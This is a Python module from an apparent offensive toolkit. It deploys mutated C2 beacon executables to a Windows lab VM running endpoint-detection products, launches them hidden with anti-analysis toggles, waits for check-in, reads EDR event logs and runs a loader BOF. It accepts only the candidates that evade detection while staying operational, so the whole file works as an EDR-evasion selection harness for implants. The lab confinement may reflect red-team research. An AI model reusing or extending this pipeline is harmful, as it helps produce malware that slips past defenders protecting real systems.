"""Static prefilter and Windows-gym EDR oracle for beacon candidates."""

from __future__ import annotations

import json
import re
import time
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any

from modules.beacon_mutation.sandbox import CandidateArtifacts

ALERT_RE = re.compile(
    r"(?i)\b(?:defender|windefend|msmpeng|edr|falcon|sentinel|crowdstrike|elastic|wazuh|"
    r"alert|blocked|quarantine|quarantined|detected|malicious|trojan|suspicious|threat)\b"
)
CLEAN_RE = re.compile(
    r"(?i)\b(?:no[_ ]threats?|no active|0 threats?|no malware|nothing found|no detections?|clean)\b"
)
PACKER_MARKERS = ("UPX!", "UPX0", "UPX1", "UPX2")
DEFAULT_SNAPSHOT = "lzmut-base"
SNAPSHOT_LIST_TIMEOUT_S = 180
SNAPSHOT_TIMEOUT_S = 1200
GUEST_TIMEOUT_S = 180
CHECKIN_TIMEOUT_S = 180.0
BEACON_LOOP_ROUNDS = 6
SNAPSHOT_FLAG = "loop_windows_mutation_snapshot"
GENERIC_DETECT_CMD = (
    "powershell -NoProfile -Command \"Get-WinEvent -FilterHashtable "
    "@{LogName='Microsoft-Windows-Windows Defender/Operational'; StartTime=(Get-Date).AddMinutes(-30)} "
    "-MaxEvents 150 -ErrorAction SilentlyContinue | Format-List\""
)


@dataclass(frozen=True)
class OracleDecision:
    """Result of evaluating one candidate against the oracle gates."""

    accepted: bool
    reasons: tuple[str, ...] = ()
    static: dict[str, Any] = field(default_factory=dict)
    detected: bool = False
    checkin: bool = False
    beacon_loop_verdict: str = ""
    records_seen: int = 0
    commands_queued: tuple[str, ...] = ()
    evidence: dict[str, Any] = field(default_factory=dict)

    def to_mapping(self) -> dict[str, Any]:
        """Serialize the decision for reports."""
        return {
            "accepted": self.accepted,
            "reasons": list(self.reasons),
            "static": dict(self.static),
            "detected": self.detected,
            "checkin": self.checkin,
            "beacon_loop_verdict": self.beacon_loop_verdict,
            "records_seen": self.records_seen,
            "commands_queued": list(self.commands_queued),
            "evidence": dict(self.evidence),
        }


class StaticPrefilter:
    """Cheap offline checks before spending lab time on a candidate."""

    def scan(self, candidate: CandidateArtifacts) -> dict[str, Any]:
        """Check candidate artefacts for obvious packer or format issues."""
        findings: list[str] = []
        blocking: list[str] = []
        for path in (candidate.beacon_path, candidate.stub_path, candidate.encrypted_path, candidate.config_path):
            if not path.is_file() or path.stat().st_size <= 0:
                blocking.append(f"missing artefact: {path.name}")
        try:
            config = json.loads(candidate.config_path.read_text(encoding="utf-8"))
            if not isinstance(config, dict) or not config.get("name"):
                blocking.append("invalid implant config")
        except (OSError, ValueError):
            config = {}
            blocking.append("implant config is not valid JSON")
        beacon_bytes = b""
        try:
            beacon_bytes = candidate.beacon_path.read_bytes()
        except OSError:
            pass
        for marker in PACKER_MARKERS:
            if marker.encode("ascii") in beacon_bytes:
                blocking.append(f"packer marker survives in beacon.exe: {marker}")
                break
        yara_matches = self._yara(candidate.beacon_path)
        if yara_matches:
            findings.extend(f"yara:{name}" for name in yara_matches[:10])
        return {
            "ok": not blocking,
            "findings": findings,
            "blocking": blocking,
            "config_name": str(config.get("name", "") or ""),
            "beacon_size": len(beacon_bytes),
            "hashes": candidate.hashes(),
        }

    def _yara(self, path: Path) -> list[str]:
        try:
            from modules.yara_scanner import YaraScanner

            hits = YaraScanner().scan_file(str(path), timeout=30) or []
        except Exception:
            return []
        names: list[str] = []
        for hit in hits:
            if isinstance(hit, dict):
                name = str(hit.get("rule") or hit.get("name") or hit.get("identifier") or "")
            else:
                name = str(hit)
            if name:
                names.append(name)
        return names


class LabOracle:
    """Evaluate a candidate by deploying it on a Windows gym EDR machine."""

    def __init__(
        self,
        *,
        target: str,
        sessions_dir: Path,
        payload: dict[str, Any],
        edr_name: str = "",
        snapshot_name: str = DEFAULT_SNAPSHOT,
        checkin_timeout_s: float = CHECKIN_TIMEOUT_S,
        beacon_loop_rounds: int = BEACON_LOOP_ROUNDS,
        winbox_module: Any = None,
        machine: Any = None,
        use_snapshot: bool | None = None,
    ) -> None:
        self.target = str(target or "").strip()
        self.sessions_dir = Path(sessions_dir)
        self.payload = dict(payload)
        self.edr_name = str(edr_name or "").strip().lower()
        self.snapshot_name = snapshot_name
        self.checkin_timeout_s = float(checkin_timeout_s)
        self.beacon_loop_rounds = int(beacon_loop_rounds)
        self._winbox = winbox_module
        self._machine = machine
        self._machine_resolved = True
        self.use_snapshot = use_snapshot
        self._machine_error = ""

    @property
    def winbox(self) -> Any:
        """Return the WinBox adapter module or import the default."""
        if self._winbox is not None:
            return self._winbox
        from modules import winbox_gym

        return winbox_gym

    def _resolve_machine(self) -> Any:
        if self._machine is not None:
            return self._machine
        from modules import edr_targets

        if self._winbox is not None and self.target:
            self._machine = edr_targets.EdrMachine(
                id="winbox",
                name="WinBox",
                ip=self.target,
                transport="winbox",
                scenario=edr_targets.WINBOX_SCENARIO,
                state="running",
                running=True,
            )
            return self._machine
        machine, error = edr_targets.resolve_machine(self.target, self.payload)
        if machine is None and not self.target:
            machine, error = edr_targets.resolve_machine("", self.payload)
        self._machine = machine
        self._machine_error = error
        return machine

    def evaluate(
        self,
        candidate: CandidateArtifacts,
        log: Any = print,
        *,
        baseline: dict[str, Any] | None = None,
    ) -> OracleDecision:
        """Run static, EDR, check-in and beacon-loop gates on a candidate."""
        static = StaticPrefilter().scan(candidate)
        if not static.get("ok"):
            return OracleDecision(
                accepted=False,
                reasons=tuple(static.get("blocking") or ("static prefilter rejected candidate",)),
                static=static,
            )
        try:
            profile = self._edr_profile()
            machine = self._resolve_machine()
            if machine is None:
                return OracleDecision(
                    accepted=False,
                    reasons=(self._machine_error or "no Windows gym machine resolved",),
                    static=static,
                )
            verified = self._verify_lab(profile, machine, log)
            if not verified.get("ok"):
                return OracleDecision(
                    accepted=False,
                    reasons=tuple(verified.get("reasons") or ["Windows gym EDR lab unavailable"]),
                    static=static,
                    evidence=verified,
                )
            snapshot = self._snapshot_enabled(machine)
            baseline_detection = None
            if snapshot:
                self._ensure_snapshot(log)
                self._restore_snapshot(log)
            else:
                log("[mutation] snapshot disabled/active gym: using detection delta without rollback")
                baseline_detection = self._collect_detection(profile, machine, candidate, log)
            uploaded = self._upload_and_launch(machine, candidate, log)
            if not uploaded.get("ok"):
                return OracleDecision(
                    accepted=False,
                    reasons=tuple(uploaded.get("reasons") or ["candidate launch failed"]),
                    static=static,
                    evidence=uploaded,
                )
            checkin = self._wait_checkin(candidate, log)
            detection = self._collect_detection(profile, machine, candidate, log)
            if baseline_detection is not None:
                detection = self._delta_detection(baseline_detection, detection)
            loop = self._run_beacon_loop(candidate, log) if checkin.get("ok") else {"verdict": "skipped"}
            reasons = self._reasons(checkin, detection, loop, baseline)
            accepted = not reasons
            self._cleanup_candidate(machine, candidate, log)
            return OracleDecision(
                accepted=accepted,
                reasons=tuple(reasons),
                static=static,
                detected=bool(detection.get("detected")),
                checkin=bool(checkin.get("ok")),
                beacon_loop_verdict=str(loop.get("verdict", "") or ""),
                records_seen=int(loop.get("records_seen", 0) or 0),
                commands_queued=tuple(loop.get("commands_queued", []) or []),
                evidence={
                    "edr": profile.name if profile else "",
                    "machine": machine.to_mapping() if hasattr(machine, "to_mapping") else {},
                    "snapshot": snapshot,
                    "checkin": checkin,
                    "detection": detection,
                    "beacon_loop": loop,
                    "candidate": {
                        "client_id": candidate.client_id,
                        "seed": candidate.seed,
                        "nonce": candidate.nonce,
                        "hashes": candidate.hashes(),
                    },
                },
            )
        except Exception as exc:
            return OracleDecision(
                accepted=False,
                reasons=(f"oracle error: {str(exc)[:200]}",),
                static=static,
            )

    def _edr_profile(self) -> Any:
        from modules import edr_catalog, orchestrator_config

        name = self.edr_name or str(orchestrator_config.edr_config().get("active", "") or "")
        if not name:
            raise RuntimeError("no active EDR configured (orchestrator.edr.active / edrs/)")
        profile = edr_catalog.get(name)
        if profile is None:
            raise RuntimeError(f"EDR profile not found: {name}")
        if profile.platform != "windows":
            raise RuntimeError(f"EDR profile is not Windows: {name}")
        return profile

    def _verify_lab(self, profile: Any, machine: Any, log: Any) -> dict[str, Any]:
        if getattr(machine, "transport", "") == "winbox":
            status = self.winbox.vm_status() or {}
            ip = str(status.get("ip", "") or "")
            target = str(getattr(machine, "ip", "") or self.target or "")
            if target and ip and ip != target:
                return {"ok": False, "reasons": [f"WinBox IP {ip} does not match target {target}"]}
            if str(status.get("state", "") or "") not in ("running",):
                up = self.winbox.ensure_vm_running() or {}
                if not up.get("success"):
                    return {"ok": False, "reasons": [str(up.get("message") or "WinBox VM did not start")]}
            from modules import edr_targets

            verify = self.winbox.run_cli(
                ["exec", "--timeout", "60", *edr_targets.winbox_command_argv(profile.verify_cmd)],
                timeout=120,
            )
            out = str(verify.get("output", "") or "")
            ok = bool(verify.get("ok")) or "RUNNING" in out.upper()
        else:
            from modules import edr_targets

            ok, out = edr_targets.guest_exec(machine, profile.verify_cmd, 120, self.payload)
            ok = ok or "RUNNING" in (out or "").upper()
        if not ok:
            return {"ok": False, "reasons": [f"EDR {profile.name} verify command failed: {out[-160:]}"]}
        log(f"[mutation] lab ready: edr={profile.name} machine={machine.name} ({machine.ip})")
        return {"ok": True, "edr": profile.name, "machine": machine.name, "ip": machine.ip, "verify": out[-200:]}

    def _snapshot_enabled(self, machine: Any) -> bool:
        if getattr(machine, "transport", "") != "winbox":
            return False
        if self.use_snapshot is not None:
            return bool(self.use_snapshot)
        raw = self.payload.get(SNAPSHOT_FLAG)
        if isinstance(raw, bool):
            return raw
        return str(raw or "").strip().lower() in ("1", "true", "yes", "on")

    def _ensure_snapshot(self, log: Any) -> None:
        listing = self.winbox.run_cli(["snapshot"], timeout=SNAPSHOT_LIST_TIMEOUT_S)
        text = str(listing.get("output", "") or "")
        if self.snapshot_name in text:
            return
        log(f"[mutation] creating baseline snapshot {self.snapshot_name}")
        created = self.winbox.run_cli(["snapshot", self.snapshot_name], timeout=SNAPSHOT_TIMEOUT_S)
        if not created.get("ok"):
            raise RuntimeError(f"could not create baseline snapshot: {str(created.get('output'))[-200:]}")

    def _restore_snapshot(self, log: Any) -> None:
        log(f"[mutation] restoring baseline snapshot {self.snapshot_name}")
        restored = self.winbox.run_cli(["restore", self.snapshot_name], timeout=SNAPSHOT_TIMEOUT_S)
        if not restored.get("ok"):
            raise RuntimeError(f"snapshot restore failed: {str(restored.get('output'))[-200:]}")
        up = self.winbox.ensure_vm_running() or {}
        if not up.get("success"):
            raise RuntimeError(f"VM did not return after snapshot restore: {str(up.get('message'))[:160]}")

    def _guest_exec(self, machine: Any, command: str, timeout_s: int = GUEST_TIMEOUT_S) -> tuple[bool, str]:
        if getattr(machine, "transport", "") == "winbox":
            from modules import edr_targets

            result = self.winbox.run_cli(
                ["exec", "--timeout", str(int(timeout_s)), *edr_targets.winbox_command_argv(command)],
                timeout=timeout_s,
            )
            return bool(result.get("ok")), str(result.get("output", "") or "")
        from modules import edr_targets

        return edr_targets.guest_exec(machine, command, timeout_s, self.payload)

    def _upload_and_launch(self, machine: Any, candidate: CandidateArtifacts, log: Any) -> dict[str, Any]:
        guest_name = f"{re.sub(r'[^A-Za-z0-9_]', '_', candidate.client_id)}.exe"
        guest_path = f"C:\\Windows\\Temp\\{guest_name}"
        if getattr(machine, "transport", "") == "winbox":
            upload = self.winbox.run_cli(["upload", str(candidate.beacon_path), guest_path], timeout=GUEST_TIMEOUT_S)
            ok = bool(upload.get("ok"))
            out = str(upload.get("output", "") or "")
        else:
            from modules import edr_targets

            ok, out = edr_targets.guest_upload(machine, candidate.beacon_path, guest_path, self.payload)
        if not ok:
            return {"ok": False, "reasons": [f"upload failed: {out[-200:]}"]}
        prefix = self._anti_analysis_prefix()
        script = f"{prefix}Start-Process -FilePath '{guest_path}' -WindowStyle Hidden"
        from modules import edr_targets

        if getattr(machine, "transport", "") == "winbox":
            launch = self.winbox.run_cli(
                ["exec", "--timeout", "120", *edr_targets.winbox_powershell_argv(script)],
                timeout=180,
            )
            launched = bool(launch.get("ok"))
            launch_out = str(launch.get("output", "") or "")
        else:
            launched, launch_out = edr_targets.guest_exec_powershell(machine, script, 120, self.payload)
        if not launched:
            return {"ok": False, "reasons": [f"launch failed: {launch_out[-200:]}"]}
        log(f"[mutation] candidate launched on guest: {guest_path}")
        return {"ok": True, "guest_path": guest_path}

    def _cleanup_candidate(self, machine: Any, candidate: CandidateArtifacts, log: Any) -> None:
        safe_id = re.sub(r"[^A-Za-z0-9_]", "_", candidate.client_id)
        try:
            self._guest_exec(machine, f"taskkill /IM {safe_id}.exe /F", 45)
        except Exception as exc:
            log(f"[mutation] candidate cleanup skipped: {str(exc)[:120]}")

    def _anti_analysis_prefix(self) -> str:
        anti = dict(self.payload.get("anti_analysis") or {})
        items = {
            "AA_SKIP_DEBUGGER": "skip_debugger",
            "AA_SKIP_BIOS": "skip_bios",
            "AA_SKIP_UPTIME": "skip_uptime",
            "AA_SKIP_RAM": "skip_ram",
        }
        parts = [f"$env:{env_key}='{1 if anti.get(key) else 0}';" for env_key, key in items.items()]
        return " ".join(parts) + " "

    def _wait_checkin(self, candidate: CandidateArtifacts, log: Any) -> dict[str, Any]:
        from modules.beacon_history import BeaconHistoryConfig, read_records
        from modules.bof_delivery import BofDeliveryConfig, beacon_connected

        cfg = BofDeliveryConfig(sessions_dir=self.sessions_dir)
        history_cfg = BeaconHistoryConfig(base_dir=self.sessions_dir.parent)
        deadline = time.monotonic() + self.checkin_timeout_s
        while True:
            try:
                if beacon_connected(candidate.client_id, config=cfg, payload=self.payload):
                    return {"ok": True, "client_id": candidate.client_id}
            except Exception:
                pass
            try:
                records = read_records(candidate.client_id, config=history_cfg)
            except Exception:
                records = []
            if records:
                return {"ok": True, "client_id": candidate.client_id, "records": len(records)}
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                return {"ok": False, "reasons": [f"no beacon check-in for {candidate.client_id}"]}
            time.sleep(min(2.0, remaining))

    def _collect_detection(self, profile: Any, machine: Any, candidate: CandidateArtifacts, log: Any) -> dict[str, Any]:
        command = str(getattr(profile, "detect_cmd", "") or "").strip()
        if getattr(machine, "transport", "") == "winbox":
            if command:
                from modules import edr_targets

                result = self.winbox.run_cli(
                    ["exec", "--timeout", "90", *edr_targets.winbox_command_argv(command)],
                    timeout=GUEST_TIMEOUT_S,
                )
                output = str(result.get("output", "") or "")
                command_ok = bool(result.get("ok"))
            else:
                result = self.winbox.run_cli(
                    ["eventlogs", "--since", "30m", "--max", "150"],
                    timeout=GUEST_TIMEOUT_S,
                )
                output = str(result.get("output", "") or "")
                command_ok = bool(result.get("ok"))
        else:
            cmd = command or GENERIC_DETECT_CMD
            if str(cmd).lower().startswith("powershell") or str(cmd).lower().startswith("pwsh"):
                from modules import edr_targets

                command_ok, output = edr_targets.guest_exec_powershell(machine, cmd.split("-Command", 1)[-1].strip(), GUEST_TIMEOUT_S, self.payload)
            else:
                command_ok, output = self._guest_exec(machine, cmd, GUEST_TIMEOUT_S)
        patterns = tuple(
            str(pattern) for pattern in (getattr(profile, "detect_patterns", ()) or ()) if str(pattern).strip()
        )
        return self.parse_detection(output, command_ok=command_ok, extra_patterns=patterns)

    def _delta_detection(self, baseline: dict[str, Any], current: dict[str, Any]) -> dict[str, Any]:
        base_alerts = {str(line) for line in (baseline.get("alerts") or [])}
        now_alerts = [str(line) for line in (current.get("alerts") or [])]
        fresh = [line for line in now_alerts if line not in base_alerts]
        return {
            "detected": bool(fresh),
            "uncertain": bool(current.get("uncertain")),
            "alerts": fresh[:20],
            "output": str(current.get("output", "") or "")[-500:],
            "baseline_alerts": len(base_alerts),
        }

    def parse_detection(
        self,
        output: str,
        command_ok: bool = True,
        extra_patterns: tuple[str, ...] = (),
    ) -> dict[str, Any]:
        """Parse EDR/eventlog output into a detection verdict."""
        text = str(output or "").strip()
        lines = [line.strip() for line in text.splitlines() if line.strip() and not line.startswith(("#< CLIXML", "<Objs "))]
        if lines and any(CLEAN_RE.search(line) for line in lines):
            return {"detected": False, "uncertain": False, "alerts": [], "output": text[-500:]}
        compiled = [ALERT_RE]
        for pattern in extra_patterns:
            try:
                compiled.append(re.compile(pattern, re.IGNORECASE))
            except re.error:
                continue
        alerts = [
            line
            for line in lines
            if any(regex.search(line) for regex in compiled) and not CLEAN_RE.search(line)
        ]
        if not command_ok:
            return {"detected": bool(alerts), "uncertain": True, "alerts": alerts[:20], "output": text[-500:]}
        if not lines:
            return {"detected": False, "uncertain": False, "alerts": [], "output": ""}
        if any(CLEAN_RE.search(line) for line in lines) and not alerts:
            return {"detected": False, "uncertain": False, "alerts": [], "output": text[-500:]}
        return {
            "detected": bool(alerts),
            "uncertain": False,
            "alerts": alerts[:20],
            "output": text[-500:],
        }

    def _run_beacon_loop(self, candidate: CandidateArtifacts, log: Any) -> dict[str, Any]:
        from modules.beacon_loop import BeaconLoopConfig, run_beacon_loop

        def authorize(command: str) -> str:
            try:
                from core.command_scope import payload_scope_refusal

                return payload_scope_refusal(command)
            except Exception:
                return ""

        interval = max(12.0, min(45.0, float(getattr(candidate, "poll_interval_s", 12.0) or 12.0)))
        report = run_beacon_loop(
            BeaconLoopConfig(
                client_id=candidate.client_id,
                goal="situational awareness and safe data discovery",
                rounds=self.beacon_loop_rounds,
                round_interval_s=interval,
                llm_enabled=False,
                platform="windows",
                pivot=False,
            ),
            log=log,
            sleep=time.sleep,
            sessions_dir=self.sessions_dir,
            authorize=authorize,
        )
        blister_ran = (
            self._wait_for_command_result(
                candidate.client_id,
                "/bof/blister_loader",
                max(120.0, interval * 8.0),
                log,
            )
            if "blister:load" in report.commands_queued
            else False
        )
        records_seen = self._records_seen(candidate.client_id)
        return {
            "verdict": report.verdict,
            "rounds_run": report.rounds_run,
            "records_seen": max(int(report.records_seen or 0), records_seen),
            "commands_queued": list(report.commands_queued),
            "blister_ran": blister_ran,
            "notes": list(report.notes),
        }

    def _records_seen(self, client_id: str) -> int:
        try:
            from modules.beacon_history import BeaconHistoryConfig, read_records

            return len(read_records(client_id, config=BeaconHistoryConfig(base_dir=self.sessions_dir.parent)))
        except Exception:
            return 0

    def _wait_for_command_result(
        self,
        client_id: str,
        marker: str,
        timeout_s: float,
        log: Any,
    ) -> bool:
        try:
            from modules.beacon_history import BeaconHistoryConfig, read_records

            config = BeaconHistoryConfig(base_dir=self.sessions_dir.parent)
            deadline = time.monotonic() + max(0.0, timeout_s)
            while True:
                try:
                    rows = read_records(client_id, config=config)
                except Exception:
                    rows = []
                for row in reversed(rows):
                    if marker in str(row.get("command", "") or ""):
                        return True
                if time.monotonic() >= deadline:
                    return False
                time.sleep(2.0)
        except Exception as exc:
            log(f"[mutation] command result wait skipped: {str(exc)[:120]}")
            return False

    def _reasons(
        self,
        checkin: dict[str, Any],
        detection: dict[str, Any],
        loop: dict[str, Any],
        baseline: dict[str, Any] | None,
    ) -> list[str]:
        reasons: list[str] = []
        if not checkin.get("ok"):
            reasons.extend(checkin.get("reasons") or ["beacon did not check in"])
        if detection.get("uncertain"):
            reasons.append("EDR detection evidence unavailable")
        if detection.get("detected"):
            reasons.append("EDR detected the candidate")
        verdict = str(loop.get("verdict", "") or "")
        if verdict not in ("success",):
            reasons.append(f"beacon_loop regression: verdict={verdict or 'missing'}")
        if int(loop.get("records_seen", 0) or 0) <= 0:
            reasons.append("beacon_loop saw no records")
        if not loop.get("commands_queued"):
            reasons.append("beacon_loop queued no commands")
        if "blister:load" in (loop.get("commands_queued") or []) and not loop.get("blister_ran", False):
            reasons.append("blister loader BOF did not complete")
        if baseline:
            if int(loop.get("records_seen", 0) or 0) < int(baseline.get("records_seen", 0) or 0):
                reasons.append("beacon_loop records decreased against baseline")
            base_hash = str(baseline.get("client_id", "") or "")
            if base_hash and loop.get("verdict") != baseline.get("verdict"):
                reasons.append("beacon_loop verdict changed against baseline")
        return reasons


__all__ = ["LabOracle", "OracleDecision", "StaticPrefilter"]
